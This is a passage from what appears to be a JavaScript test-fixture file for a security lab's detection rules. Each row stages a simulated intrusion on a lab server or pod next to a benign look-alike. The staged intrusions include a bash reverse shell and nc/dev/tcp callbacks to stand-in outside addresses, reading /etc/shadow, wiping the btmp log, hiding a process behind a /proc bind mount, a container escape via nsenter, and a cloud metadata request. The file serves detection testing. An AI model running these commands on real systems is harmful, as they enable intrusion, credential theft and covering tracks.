// SPDX-License-Identifier: AGPL-3.0-only
// The Security lab's rows for Programs, Network and stepping out of a container (ADR-355,
// ADR-356): what runs on a machine once somebody is in, next to what installers, backups, CI
// runners and administrators do. security-rows.mjs and security-rows-people.mjs say what the
// fields mean.
//
// Nothing here is malicious, and nothing leaves the machine: the "programs" are copies of bash,
// sleep and busybox that wait or count, and the "internet" is a network namespace of the same
// machine with addresses of the documentation's ranges. It has a name server of its own, so a
// real mining pool's name is asked for there and nowhere else, and leads there.
//
//   over         what somebody did stays told after the page's steps ended it: 'ended' when the
//                finding has to say that the program stopped, 'paused' that its container stands still
//   quietAll     no check at all may call this strange or a break-in (quiet: the row's own check)
//   needs        'relay': the lab's own relay in the backend's list (security-lab.mjs)
import { readFileSync } from 'node:fs';
import {
  app,
  apply,
  APT,
  container,
  idle,
  lib,
  noApp,
  noContainer,
  noUnit,
  NS,
  plain,
  unit,
  web,
} from './security-kit.mjs';

const RUN = (Math.floor(Date.now() / 1000) % 1e7).toString(36);
/** An address of the lab's outside; rows that end what talks to one have one of their own. */
export const out = (n) => `198.51.100.${n}`;
const NAMES = out(9);
const base = `${lib}/postgres:18-alpine`;
const store = `${lib}/redis:8-alpine`;
export const snake = `${lib}/python:3.13-alpine`;

/** A name from our own list of pools: the one people meet most. */
export const POOL = JSON.parse(
  readFileSync(new URL('../../../backend/assets/security/pools.json', import.meta.url), 'utf8'),
)
  .flatMap((p) => p.hosts)
  .find((h) => h === 'pool.supportxmr.com');
/** The lab's own relay; `security-lab.mjs relay` says how it gets into the backend's list of Tor's. */
export const RELAY = `${out(13)}:9001`;
/** Who connects here gets what is in orders.sh, as a shell that somebody took over does. */
export const ORDERS_PORT = 4445;

/**
 * The outside: names, a pool, a relay, somewhere to put things, seventy machines that answer on
 * SSH's port, and what a cloud gives its machines their keys at.
 */
const OUTSIDE = `mkdir -p /opt/lab/run
ip netns list | grep -q '^away' || { ip netns add away; ip link add lab-away type veth peer name eth0 netns away; ip addr add 198.51.100.1/24 dev lab-away; ip link set lab-away up; ip -n away addr add 198.51.100.9/24 dev eth0; ip -n away link set eth0 up; ip -n away link set lo up; }
for i in $(seq 10 39) $(seq 100 169); do ip -n away addr replace 198.51.100.$i/24 dev eth0; done; ip -n away addr replace 169.254.169.254/32 dev eth0
ip route replace 169.254.169.254/32 dev "$(ip -o route get 198.51.100.9 | sed 's/.* dev \\([^ ]*\\) .*/\\1/')"
cat > /opt/lab/outside.py <<'PY'
import asyncio, socket, struct
NAMES = {'${POOL}': '${out(9)}', 'backup.lab.example': '${out(10)}', 'api.lab.example': '${out(17)}'}
class Dns(asyncio.DatagramProtocol):
    def connection_made(self, t): self.t = t
    def datagram_received(self, q, who):
        labels, i = [], 12
        while q[i]: labels.append(q[i + 1:i + 1 + q[i]].decode()); i += q[i] + 1
        a, kind = NAMES.get('.'.join(labels).lower()), struct.unpack('!H', q[i + 1:i + 3])[0]
        ok = a and kind == 1
        body = b'\\xc0\\x0c\\0\\1\\0\\1\\0\\0\\0\\x3c\\0\\4' + socket.inet_aton(a) if ok else b''
        self.t.sendto(q[:2] + (b'\\x81\\x80' if a else b'\\x81\\x83') + b'\\0\\1' + struct.pack('!H', 1 if ok else 0) + b'\\0\\0\\0\\0' + q[12:i + 5] + body, who)
async def takes(r, w):
    try:
        while await r.read(1 << 20): pass
    except OSError: pass
    w.close()
async def keys(r, w):
    await r.readline(); w.write(b'HTTP/1.0 200 OK\\r\\nContent-Length: 3\\r\\n\\r\\nlab'); await w.drain(); w.close()
async def orders(r, w):
    w.write(open('/opt/lab/run/orders.sh', 'rb').read()); await w.drain(); await takes(r, w)
async def main():
    await asyncio.get_running_loop().create_datagram_endpoint(Dns, local_addr=('${NAMES}', 53)) # answers from the address it was asked at
    await asyncio.start_server(keys, '169.254.169.254', 80)
    await asyncio.start_server(orders, '0.0.0.0', ${ORDERS_PORT})
    for p in (22, 443, 3333, 4444, 8443, 9001): await asyncio.start_server(takes, '0.0.0.0', p, backlog=500)
    await asyncio.Event().wait()
asyncio.run(main())
PY
cat > /opt/lab/ask.py <<'PY'
import socket, struct, sys
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(5)
s.sendto(struct.pack('!6H', 7, 256, 1, 0, 0, 0) + b''.join(bytes([len(p)]) + p.encode() for p in sys.argv[1].split('.')) + b'\\0\\0\\1\\0\\1', ('${NAMES}', 53))
print(socket.inet_ntoa(s.recv(512)[-4:]))
PY
${unit('lab-outside', '--property=Restart=always --property=NetworkNamespacePath=/run/netns/away /usr/bin/python3 /opt/lab/outside.py')}; sleep 2
python3 /opt/lab/ask.py api.lab.example | grep -qF ${out(17)}
`;

// ---- on servers -----------------------------------------------------------------------------

/** Started the way a hole in an app does it: by a shell of a service, in no login. */
const start = (name, script) => `mkdir -p /opt/lab/run
cat > /opt/lab/run/${name}.sh <<'RUN'
${script}
RUN
${unit(name, `/bin/bash /opt/lab/run/${name}.sh`)}`;
/** A copy of bash under this name that connects there and waits. */
const talks = (file, n, port, seconds = 1800) =>
  `exec ${file} -c 'exec 3<>/dev/tcp/${out(n)}/${port}; read -t ${seconds} -u 3 x'`;
/**
 * The same, connecting anew every fifteen seconds. It waits by itself, without a sleep: a service
 * of two programs is shown as those.
 */
const calls = (file, n, port) =>
  `cp /bin/bash ${file}; [ -p /opt/lab/run/never ] || mkfifo /opt/lab/run/never; exec ${file} -c 'exec 4<>/opt/lab/run/never; while :; do exec 3<>/dev/tcp/${out(n)}/${port}; exec 3>&-; read -t 15 -u 4 x; done'`;
/** Sends 140 MB there in half a minute. */
const sends = (file, n) =>
  `cp /bin/bash ${file}; exec ${file} -c 'exec 3<>/dev/tcp/${out(n)}/8443; for i in $(seq 35); do head -c 4000000 /dev/zero >&3; sleep 1; done; read -t 600 -u 3 x'`;
const gone = (...files) => `rm -f ${files.join(' ')}`;
/** One word for a shell, whatever is in it. */
export const word = (s) => `'${s.replaceAll("'", `'"'"'`)}'`;
const inBox = (name, script) => `docker exec ${name} sh -c ${word(script)}`;
/** A terminal, as somebody has one who types. */
const typed = (cmd) => `script -qec ${word(cmd)} /dev/null </dev/null >/dev/null 2>&1`;
/** Out of a container with enough rights to do it without a hole in Linux. */
const outOf = 'nsenter -t 1 -m -- /bin/true';
const LOOSE =
  '--pid=host --cap-add SYS_ADMIN --cap-add SYS_PTRACE --cap-add SYS_CHROOT --security-opt apparmor=unconfined --security-opt seccomp=unconfined';

const SERVERS = [
  {
    check: 'run_from_tmp',
    vm: 'rocky',
    does: 'a hidden program in /tmp stays connected to the outside',
    run: start('lab-x', `cp /bin/bash /tmp/.lab-x; ${talks('/tmp/.lab-x', 11, 4444)}`),
    find: { node: 'rocky', path: '/tmp/.lab-x' },
    level: 'break-in',
    twin: 'an installer in /tmp that downloads for 40 seconds',
    twinRun: start(
      'lab-installer',
      `cp /bin/bash /tmp/lab-installer; ${talks('/tmp/lab-installer', 11, 443, 40).replace('exec ', '')}; rm -f /tmp/lab-installer`,
    ),
    quietAll: { path: '/tmp/lab-installer' },
    says: { 0: /\/tmp\/\.lab-x/ },
    over: 'ended',
    clean: `${noUnit('lab-x', 'lab-installer')}; ${gone('/tmp/.lab-x', '/tmp/lab-installer')}`,
  },
  {
    check: 'run_deleted',
    vm: 'debian',
    does: 'a program in /tmp deletes its own file once it runs',
    run: start(
      'lab-gone',
      'cp /bin/sleep /tmp/lab-gone; (sleep 2; rm -f /tmp/lab-gone) & exec /tmp/lab-gone 1800',
    ),
    find: { node: 'debian', path: '/tmp/lab-gone' },
    level: 'break-in',
    twin: 'an update replaces the file of a service that has run for long',
    twinRun:
      'cp /bin/sleep /usr/local/bin/lab-daemon.new; mv -f /usr/local/bin/lab-daemon.new /usr/local/bin/lab-daemon; ls -l /proc/$(systemctl show -p MainPID --value lab-daemon)/exe | grep -q deleted',
    quietAll: { path: '/usr/local/bin/lab-daemon' },
    says: { 0: /\/tmp\/lab-gone 1800/ },
    over: 'ended',
    clean: noUnit('lab-gone'),
  },
  {
    check: 'run_memory_only',
    vm: 'rocky',
    does: 'a program that has no file, only memory',
    run: `cat > /opt/lab/mem.py <<'PY'
import os
fd = os.memfd_create("k", 0)
os.write(fd, open("/bin/sleep", "rb").read())
os.execv("/proc/self/fd/%d" % fd, ["sleep", "1800"])
PY
${unit('lab-mem', '/usr/bin/python3 /opt/lab/mem.py')}`,
    find: { node: 'rocky', path: '' },
    level: 'break-in',
    twin: 'Docker starts containers and commands in them, from a copy of itself in memory',
    twinVm: 'ubuntu',
    twinRun: `for i in $(seq 12); do docker run --rm ${plain} true; docker exec lab-calm true; done`,
    quietAll: { node: 'ubuntu', path: '' },
    over: 'ended',
    clean: noUnit('lab-mem'),
  },
  {
    check: 'mining',
    vm: 'rocky',
    does: 'a program with a miner’s name connects to a pool',
    run: start(
      'lab-coin',
      `cp /bin/bash /usr/local/bin/xmrig; python3 /opt/lab/ask.py ${POOL}; ${talks('/usr/local/bin/xmrig', 9, 3333)}`,
    ),
    find: { node: 'rocky', path: '/usr/local/bin/xmrig', signs: ['pool', 'miner'] },
    level: 'break-in',
    twin: 'a backup tool talks to its own server, on the same port',
    twinRun: start(
      'lab-saves',
      `cp /bin/bash /usr/local/bin/lab-saves; python3 /opt/lab/ask.py backup.lab.example; ${talks('/usr/local/bin/lab-saves', 10, 3333)}`,
    ),
    quietAll: { path: '/usr/local/bin/lab-saves' },
    says: { 0: /\/usr\/local\/bin\/xmrig/ },
    words: 'systemctl stop lab-coin',
    over: 'ended',
    clean: `${noUnit('lab-coin', 'lab-saves')}; ${gone('/usr/local/bin/xmrig', '/usr/local/bin/lab-saves')}`,
  },
  {
    check: 'mining',
    vm: 'debian',
    patience: 14,
    does: 'a program with a miner’s name uses a whole core for ten minutes, and nobody sees with whom it talks',
    run: start(
      'lab-coin',
      `cp /bin/bash /usr/local/bin/minerd; exec /usr/local/bin/minerd -c 'while :; do :; done'`,
    ),
    find: { node: 'debian', path: '/usr/local/bin/minerd', signs: ['miner', 'hot'] },
    level: 'break-in',
    twin: 'a video is converted, with a whole core for as long',
    twinVm: 'ubuntu',
    twinRun: start(
      'lab-video',
      `cp /bin/bash /usr/local/bin/lab-video; exec /usr/local/bin/lab-video -c 'while :; do :; done'`,
    ),
    quietAll: { path: '/usr/local/bin/lab-video' },
    says: { 0: /\/usr\/local\/bin\/minerd/ },
    words: 'systemctl stop lab-coin',
    over: 'ended',
    clean: `${noUnit('lab-coin', 'lab-video')}; ${gone('/usr/local/bin/minerd', '/usr/local/bin/lab-video')}`,
  },
  {
    check: 'server_shell',
    vm: 'ubuntu',
    turn: 'postgres',
    does: 'a query makes PostgreSQL run a program',
    // The shells of a server's first two minutes are its start scripts'.
    run: `until [ "$(ps -o etimes= -p "$(cat /run/postgresql/*-main.pid)")" -gt 130 ]; do sleep 5; done
cd /tmp; sudo -u postgres psql -qc "COPY (SELECT 1) TO PROGRAM 'cat > /dev/null'"`,
    find: { node: 'ubuntu', by: 'postgres', kind: 'service' },
    level: 'odd',
    twin: 'a PostgreSQL that has always saved its log with a script of its own',
    quietAll: { name: 'lab-base' },
    answer: 'done',
    clean: ':',
  },
  {
    check: 'fake_kernel_name',
    vm: 'debian',
    does: 'a program calls itself one of the kernel’s threads',
    run: start('lab-false', `exec -a '[kworker/0:1]' sleep 1800`),
    find: { node: 'debian' },
    level: 'break-in',
    twin: 'a worker that puts its own name in brackets, as Celery does',
    twinRun: `cp /bin/sleep /usr/local/bin/lab-worker; ${start('lab-worker', `exec -a '[celeryd: lab]' /usr/local/bin/lab-worker 1800`)}`,
    quietAll: { path: '/usr/local/bin/lab-worker' },
    says: { 0: /\[kworker\/0:1\]/ },
    over: 'ended',
    clean: `${noUnit('lab-false', 'lab-worker')}; ${gone('/usr/local/bin/lab-worker')}`,
  },
  {
    check: 'reverse_shell',
    vm: 'rocky',
    does: 'a service’s shell takes its orders from an address outside',
    run: start('lab-callback', `bash -i >& /dev/tcp/${out(12)}/4444 0>&1`),
    find: { node: 'rocky', tied: true },
    level: 'break-in',
    twin: 'somebody works in a shell over SSH, and systemd starts a small script for each visitor',
    twinVm: 'ubuntu',
    twinRun: `printf '[Socket]\\nListenStream=7707\\nAccept=yes\\n' > /run/systemd/system/lab-hello.socket
printf '[Service]\\nExecStart=-/bin/sh -c "echo hello; sleep 2"\\nStandardInput=socket\\n' > /run/systemd/system/lab-hello@.service
systemctl daemon-reload; systemctl start lab-hello.socket
for i in 1 2 3; do ip netns exec office timeout 5 bash -c 'exec 3<>/dev/tcp/192.0.2.1/7707; cat <&3' | grep -q hello; done
(ip netns exec office ssh -tt -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -i /opt/lab/key -o BatchMode=yes lab-day@192.0.2.1 'bash -c "sleep 100; true"' </dev/null >/dev/null 2>&1 &)`,
    quietAll: { node: 'ubuntu', tied: true },
    over: 'ended',
    answer: 'done',
    clean: `${noUnit('lab-callback', 'lab-hello.socket')}; rm -f /run/systemd/system/lab-hello.socket /run/systemd/system/lab-hello@.service; systemctl daemon-reload`,
  },
  {
    check: 'exec_not_in_image',
    vm: 'ubuntu',
    does: 'a container runs a program its image never had',
    run: inBox(
      'lab-box',
      'cp /bin/busybox /usr/local/bin/lab-tool; mkdir -p /opt/lab; ln -sf /usr/local/bin/lab-tool /opt/lab/sleep; (/opt/lab/sleep 1800 >/dev/null 2>&1 </dev/null &)',
    ),
    find: { node: 'ubuntu', name: 'lab-box', path: '/usr/local/bin/lab-tool' },
    level: 'odd',
    twin: 'somebody installs a program with apt in a container and lets it run',
    twinRun:
      "docker exec lab-day bash -c '(apt-get update -qq; apt-get install -y -qq --reinstall cron) >/dev/null 2>&1; rm -f /var/run/crond.pid; cron; test -s /var/run/crond.pid'",
    quietAll: { name: 'lab-day' },
    says: { 0: /sleep 1800/ },
    over: 'ended',
    clean: inBox('lab-box', 'pkill -x sleep; rm -rf /usr/local/bin/lab-tool /opt/lab; true'),
  },
  {
    check: 'container_shell',
    vm: 'ubuntu',
    does: 'somebody opens a shell in a container',
    run: typed("docker exec -it lab-spare sh -c 'sleep 2'"),
    find: { node: 'ubuntu', name: 'lab-spare' },
    level: 'odd',
    twin: 'health checks and scripts run commands in containers all day',
    twinRun:
      "for i in $(seq 10); do docker exec lab-calm sh -c 'wget -qO- http://127.0.0.1/ >/dev/null'; done",
    quietAll: { name: 'lab-calm' },
    answer: 'done',
    clean: ':',
  },
  {
    check: 'scan_tool',
    vm: 'debian',
    does: 'a program that looks for open ports on whole networks is started',
    run: `cp /bin/sleep /usr/local/bin/masscan; ${start('lab-scan', 'exec /usr/local/bin/masscan 1800')}`,
    find: { node: 'debian', path: '/usr/local/bin/masscan' },
    level: 'odd',
    twin: 'somebody looks at the machine’s own ports, and pings another one',
    twinRun: `ss -ltnp >/dev/null; ping -c 3 ${out(9)} >/dev/null; cp /bin/sleep /usr/local/bin/lab-portmap; ${start('lab-portmap', 'exec /usr/local/bin/lab-portmap 600')}`,
    quietAll: { path: '/usr/local/bin/lab-portmap' },
    // What lies in /usr/local may be your own: the page has no command that ends it.
    words: 'systemctl stop lab-scan',
    over: 'ended',
    answer: 'done',
    clean: `${noUnit('lab-scan', 'lab-portmap')}; ${gone('/usr/local/bin/masscan', '/usr/local/bin/lab-portmap')}`,
  },
  {
    // Not on Red Hat's family: SELinux lets nobody lay anything over a service's process there.
    check: 'process_hidden',
    vm: 'ubuntu',
    patience: 6,
    does: 'something is laid over a program in the process list',
    run: `cp /bin/sleep /usr/local/bin/lab-hidden; ${unit('lab-hidden', '/usr/local/bin/lab-hidden 1800')}; sleep 1
mkdir -p /opt/lab/empty; mount --bind /opt/lab/empty /proc/$(systemctl show -p MainPID --value lab-hidden)`,
    find: { node: 'ubuntu', path: '/usr/local/bin/lab-hidden' },
    level: 'break-in',
    twin: 'a build starts and ends hundreds of programs while the list is read',
    twinRun: `cp /bin/true /usr/local/bin/lab-short; ${start('lab-build', 'for i in $(seq 300); do for j in $(seq 40); do /usr/local/bin/lab-short; done; sleep 0.5; done')}`,
    quietAll: { path: '/usr/local/bin/lab-short' },
    says: { 0: /\/proc\/\d+/ },
    // "Don't trust this server any more": the lab's is a throwaway one, and ends it by hand.
    words: `grep -E ' /proc/[0-9]+ ' /proc/mounts | awk '{print $2}' | while read m; do umount $m; done; systemctl stop lab-hidden`,
    over: 'ended',
    clean: `grep -E ' /proc/[0-9]+ ' /proc/mounts | awk '{print $2}' | while read m; do umount $m; done; ${noUnit('lab-hidden', 'lab-build')}; ${gone('/usr/local/bin/lab-hidden', '/usr/local/bin/lab-short')}`,
  },
  {
    check: 'secrets_read',
    vm: 'rocky',
    does: 'a service reads the file with the passwords’ hashes',
    run: start('lab-reader', 'cat /etc/shadow > /dev/null; sleep 5'),
    find: { node: 'rocky', name: 'lab-reader.service', file: 'shadow' },
    level: 'odd',
    twin: 'an administrator looks at it in a login, and the nightly backup reads it as always',
    twinRun: 'cat /etc/shadow > /dev/null; systemctl start lab-nightly',
    quietAll: [{ node: 'rocky', kind: 'login' }, { name: 'lab-nightly.service' }],
    answer: 'done',
    clean: noUnit('lab-reader'),
  },
  {
    check: 'logs_wiped',
    vm: 'ubuntu',
    does: 'a service empties the list of wrong logins',
    run: `echo x >> /var/log/btmp; ${start('lab-wiper', 'truncate -s 0 /var/log/btmp; sleep 5')}`,
    find: { node: 'ubuntu', file: 'btmp', name: 'lab-wiper.service' },
    level: 'odd',
    twin: 'logrotate puts every log away, and a program empties its own',
    twinRun: `logrotate -f /etc/logrotate.conf >/dev/null 2>&1 || true; ${start('lab-tidy', 'mkdir -p /var/log/lab; echo x > /var/log/lab/app.log; sleep 1; truncate -s 0 /var/log/lab/app.log')}`,
    quietAll: [{ file: 'syslog' }, { file: 'auth.log' }, { name: 'lab-tidy.service' }],
    answer: 'done',
    clean: `${noUnit('lab-wiper', 'lab-tidy')}; rm -rf /var/log/lab`,
  },
  {
    check: 'mining_pool',
    vm: 'ubuntu',
    does: 'a program with an ordinary name connects to a mining pool',
    run: start(
      'lab-sync',
      `cp /bin/bash /usr/local/bin/lab-sync; python3 /opt/lab/ask.py ${POOL}; ${talks('/usr/local/bin/lab-sync', 9, 3333)}`,
    ),
    find: { node: 'ubuntu', path: '/usr/local/bin/lab-sync', kind: 'service' },
    level: 'break-in',
    twin: 'another one connects to a server of its own, on the same port',
    twinRun: start(
      'lab-stats',
      `cp /bin/bash /usr/local/bin/lab-stats; python3 /opt/lab/ask.py backup.lab.example; ${talks('/usr/local/bin/lab-stats', 10, 3333)}`,
    ),
    quietAll: { path: '/usr/local/bin/lab-stats' },
    says: { 0: /\/usr\/local\/bin\/lab-sync/ },
    words: 'systemctl stop lab-sync',
    over: 'ended',
    clean: `${noUnit('lab-sync', 'lab-stats')}; ${gone('/usr/local/bin/lab-sync', '/usr/local/bin/lab-stats')}`,
  },
  {
    check: 'tor',
    vm: 'rocky',
    needs: 'relay',
    does: 'a program connects to where the Tor network is entered (a relay of the lab’s own)',
    run: start(
      'lab-onion',
      `cp /bin/bash /usr/local/bin/lab-onion; ${talks('/usr/local/bin/lab-onion', 13, 9001)}`,
    ),
    find: { node: 'rocky', path: '/usr/local/bin/lab-onion' },
    level: 'odd',
    twin: 'another one reads a website on the same address',
    twinRun: start(
      'lab-page',
      `cp /bin/bash /usr/local/bin/lab-page; ${talks('/usr/local/bin/lab-page', 13, 443)}`,
    ),
    quietAll: { path: '/usr/local/bin/lab-page' },
    says: { 0: /\/usr\/local\/bin\/lab-onion/ },
    words: 'systemctl stop lab-onion',
    over: 'ended',
    clean: `${noUnit('lab-onion', 'lab-page')}; ${gone('/usr/local/bin/lab-onion', '/usr/local/bin/lab-page')}`,
  },
  {
    check: 'raw_ip',
    vm: 'ubuntu',
    patience: 12,
    does: 'a service calls an address without a name every 15 seconds',
    run: start(`lab-caller-${RUN}`, calls('/usr/local/bin/lab-caller', 14, 8443)),
    find: { node: 'ubuntu', name: `lab-caller-${RUN}.service` },
    level: 'odd',
    twin: 'another one calls a server with a name as often',
    twinRun: start(
      `lab-named-${RUN}`,
      `python3 /opt/lab/ask.py api.lab.example; ${calls('/usr/local/bin/lab-named', 17, 8443)}`,
    ),
    quietAll: { name: `lab-named-${RUN}.service` },
    answer: 'ours',
    clean: `${noUnit(`lab-caller-${RUN}`, `lab-named-${RUN}`)}; ${gone('/usr/local/bin/lab-caller', '/usr/local/bin/lab-named')}`,
  },
  {
    check: 'large_upload',
    vm: 'ubuntu',
    patience: 8,
    does: 'a service sends 140 MB to an address nobody sent anything to before',
    run: start(`lab-sender-${RUN}`, sends('/usr/local/bin/lab-sender', 15)),
    find: { node: 'ubuntu', name: `lab-sender-${RUN}.service` },
    level: 'odd',
    // "Always" is more than a day here. In a lab that was made today its database has to say so:
    //   UPDATE egress_destinations SET first_seen = first_seen - interval '2 days'
    //    WHERE source->>'workload' = 'lab-nightly.service';
    twin: 'the nightly backup sends as much to where it always does',
    twinRun: 'systemctl start --no-block lab-nightly',
    quietAll: { name: 'lab-nightly.service' },
    answer: 'ours',
    clean: `${noUnit(`lab-sender-${RUN}`)}; ${gone('/usr/local/bin/lab-sender')}`,
  },
  {
    check: 'attacking_others',
    vm: 'debian',
    does: 'a program tries 80 addresses on Telnet’s port within a second',
    run: start(
      'lab-doors',
      `cp /bin/bash /usr/local/bin/lab-doors; exec /usr/local/bin/lab-doors -c 'for i in $(seq 170 249); do (exec 3<>/dev/tcp/198.51.100.$i/23) 2>/dev/null & done; read -t 1800 < <(sleep 1800)'`,
    ),
    find: { node: 'debian', name: 'lab-doors.service', port: 23 },
    level: 'break-in',
    twin: 'Ansible goes over SSH to 70 servers of the team, and all of them answer',
    twinRun: start(
      'lab-fleet',
      `cp /bin/bash /usr/local/bin/lab-fleet; exec /usr/local/bin/lab-fleet -c 'for i in $(seq 100 169); do (exec 3<>/dev/tcp/198.51.100.$i/22; read -t 20 -u 3 x) & done; read -t 600 < <(sleep 600)'`,
    ),
    quietAll: { name: 'lab-fleet.service' },
    over: 'ended',
    answer: 'done',
    clean: `${noUnit('lab-doors', 'lab-fleet')}; ${gone('/usr/local/bin/lab-doors', '/usr/local/bin/lab-fleet')}`,
  },
  {
    check: 'database_calls_out',
    vm: 'ubuntu',
    patience: 6,
    does: 'a Redis that never called anybody connects to the outside',
    run: `docker exec -d lab-store sh -c 'sleep 600 | nc ${out(16)} 8443'`,
    find: { node: 'ubuntu', name: 'lab-store' },
    level: 'odd',
    twin: 'an app beside it calls out, which is an app’s work',
    twinRun: `docker exec -d lab-calm sh -c 'sleep 600 | nc ${out(17)} 8443'`,
    quietAll: { name: 'lab-calm' },
    answer: 'ours',
    clean: `docker restart -t 1 lab-store lab-calm >/dev/null`,
  },
  {
    check: 'cloud_keys',
    vm: 'ubuntu',
    does: 'a container asks for the keys a cloud gives its machine',
    run: inBox('lab-keys', 'wget -qO- -T 5 http://169.254.169.254/latest/meta-data/ >/dev/null'),
    find: { node: 'ubuntu', name: 'lab-keys' },
    level: 'odd',
    twin: 'the machine itself asks, as cloud-init does at every start',
    twinRun: start(
      'lab-cloud-init',
      'python3 -c "import urllib.request as u; u.urlopen(\'http://169.254.169.254/latest/meta-data/\', timeout=5).read()"; sleep 90',
    ),
    quietAll: { name: 'lab-cloud-init.service' },
    answer: 'done',
    clean: noUnit('lab-cloud-init'),
  },
  {
    check: 'container_escape',
    vm: 'ubuntu',
    does: 'a program in a container without full power gets onto the server itself',
    run: `docker unpause lab-loose >/dev/null 2>&1 || true; docker exec lab-loose ${outOf}`,
    find: { node: 'ubuntu', name: 'lab-loose' },
    level: 'break-in',
    twin: 'Docker itself goes into a container for each command',
    twinRun:
      'for i in $(seq 10); do docker exec lab-calm true; done; nsenter -t $(docker inspect -f "{{.State.Pid}}" lab-calm) -m -- /bin/true',
    quietAll: { name: 'lab-calm' },
    over: 'paused',
    answer: 'done',
    clean: 'docker unpause lab-loose >/dev/null 2>&1 || true',
  },
  {
    check: 'container_escape',
    vm: 'ubuntu',
    does: 'one with full power does it, which it may',
    run: `docker unpause lab-full >/dev/null 2>&1 || true; docker exec lab-full ${outOf}`,
    find: { node: 'ubuntu', name: 'lab-full', powerful: true },
    level: 'odd',
    twin: 'another one with full power that stays inside',
    twinRun: 'docker exec lab-full-too true',
    quietAll: { name: 'lab-full-too' },
    over: 'paused',
    answer: 'done',
    clean: 'docker unpause lab-full >/dev/null 2>&1 || true',
  },
];

// ---- on a node ------------------------------------------------------------------------------

/** One command in a workload's pod, without a terminal: how the lab gets its stand-ins in. */
const inPod = (name, script) =>
  `timeout 60 kubectl -n ${NS} exec deploy/${name} -- sh -c ${word(script)} </dev/null`;
/** A program that goes on when the command that started it is over. */
const goesOn = (cmd) => `({ ${cmd}; } >/dev/null 2>&1 </dev/null &)`;
/** A copy of busybox in a folder, with the tools it is there: what runs is that one file. */
export const copyAs = (folder, file, ...tools) =>
  `mkdir -p ${folder}; cp /bin/busybox ${folder}/${file}; ${tools.map((t) => `ln -sf ${file} ${folder}/${t}`).join('; ')}`;
/** The pods the steps delete come back from their image, which puts the row back too. */
const fresh = (...names) =>
  `${names.map((n) => `kubectl -n ${NS} rollout restart deployment/${n} >/dev/null 2>&1 || true; rm -f /home/*/${n}-*.log`).join('\n')}`;
const loose = {
  ...idle,
  securityContext: {
    capabilities: { add: ['SYS_ADMIN', 'SYS_PTRACE', 'SYS_CHROOT'] },
    seccompProfile: { type: 'Unconfined' },
    appArmorProfile: { type: 'Unconfined' },
  },
};
const python = (code) => `python3 -c "${code}"`;

/** Each row that ends with "delete the pod" has a workload of its own; no row changes lab-calm. */
const PODS = [
  app('lab-calm', web),
  app('lab-p-tmp', web),
  app('lab-p-gone', web),
  app('lab-p-mem', snake, { container: idle }),
  app('lab-p-coin', web),
  app('lab-p-false', snake, { container: idle }),
  app('lab-p-back', web),
  app('lab-p-new', web),
  app('lab-p-shell', web),
  app('lab-p-scan', web),
  app('lab-p-token', web),
  app('lab-p-wipe', plain, {
    container: { ...idle, volumeMounts: [{ name: 'd', mountPath: '/lab' }] },
    pod: { volumes: [{ name: 'd', hostPath: { path: '/var/log' } }] },
  }),
  app('lab-p-pool', web),
  app('lab-p-onion', web),
  app(`lab-p-raw`, web),
  app(`lab-p-sender`, web),
  app('lab-p-doors', web),
  app('lab-p-cloud', web),
  app('lab-p-loose', plain, { container: loose, pod: { hostPID: true } }),
  app('lab-p-full', plain, {
    container: { ...idle, securityContext: { privileged: true } },
    pod: { hostPID: true },
  }),
  app('lab-store', store),
  app('lab-base', base, {
    container: { env: [{ name: 'POSTGRES_PASSWORD', value: 'lab-only' }] },
  }),
  // It saves its log with a script of its own, since its first day.
  app('lab-base-saves', base, {
    container: {
      env: [{ name: 'POSTGRES_PASSWORD', value: 'lab-only' }],
      args: ['-c', 'archive_mode=on', '-c', 'archive_command=true %p', '-c', 'archive_timeout=30'],
      livenessProbe: {
        exec: {
          command: [
            'psql',
            '-U',
            'postgres',
            '-qc',
            'CREATE TABLE IF NOT EXISTS lab (n int)',
            '-qc',
            'INSERT INTO lab VALUES (1)',
            '-qc',
            'SELECT pg_switch_wal()',
          ],
        },
        periodSeconds: 30,
        initialDelaySeconds: 20,
        failureThreshold: 20,
      },
    },
  }),
  // It asks the cluster all day, with its token.
  app('lab-watches', snake, {
    container: {
      command: [
        'python3',
        '-c',
        "import time\nwhile True: open('/var/run/secrets/kubernetes.io/serviceaccount/token').read(); time.sleep(20)",
      ],
    },
  }),
];

const KUBERNETES = [
  {
    check: 'run_from_tmp',
    does: 'a hidden program in a pod’s /tmp stays connected to the outside',
    run: inPod(
      'lab-p-tmp',
      `${copyAs('/tmp', '.lab-x', 'nc')}; ${goesOn(`sleep 1800 | /tmp/nc ${out(21)} 4444`)}`,
    ),
    find: { name: 'lab-p-tmp', path: '/tmp/.lab-x' },
    level: 'break-in',
    twin: 'a pod’s own start script unpacks a tool into /tmp and runs it for 30 seconds',
    twinRun: inPod(
      'lab-calm',
      `${copyAs('/tmp/lab-setup', 'setup', 'sleep')}; ${goesOn('/tmp/lab-setup/sleep 30; rm -rf /tmp/lab-setup')}`,
    ),
    quietAll: { name: 'lab-calm' },
    says: { 0: /lab-p-tmp-/ },
    over: 'ended',
    clean: fresh('lab-p-tmp'),
  },
  {
    check: 'run_deleted',
    does: 'a program in a pod’s /tmp deletes its own file once it runs',
    run: inPod(
      'lab-p-gone',
      `cp /bin/busybox /tmp/sleep; ${goesOn('/tmp/sleep 1800')}; sleep 2; rm -f /tmp/sleep`,
    ),
    find: { name: 'lab-p-gone', path: '/tmp/sleep' },
    level: 'break-in',
    twin: 'an app deletes the files it worked with',
    twinRun: inPod('lab-calm', 'cp /bin/busybox /tmp/lab-work; sleep 2; rm -f /tmp/lab-work'),
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    clean: fresh('lab-p-gone'),
  },
  {
    check: 'run_memory_only',
    does: 'a program in a pod that has no file, only memory',
    run: inPod(
      'lab-p-mem',
      goesOn(
        python(
          "import os; f=os.memfd_create('k',0); os.write(f,open('/bin/busybox','rb').read()); os.execv('/proc/self/fd/%d'%f,['sleep','1800'])",
        ),
      ),
    ),
    find: { name: 'lab-p-mem', path: '' },
    level: 'break-in',
    twin: 'the runtime starts commands in pods, from a copy of itself in memory',
    twinRun: `for i in $(seq 10); do ${inPod('lab-calm', 'true')}; done`,
    quietAll: { name: 'lab-calm' },
    over: 'ended',
    clean: fresh('lab-p-mem'),
  },
  {
    check: 'mining',
    does: 'a program in a pod with a miner’s name connects to a pool and uses a core',
    run: inPod(
      'lab-p-coin',
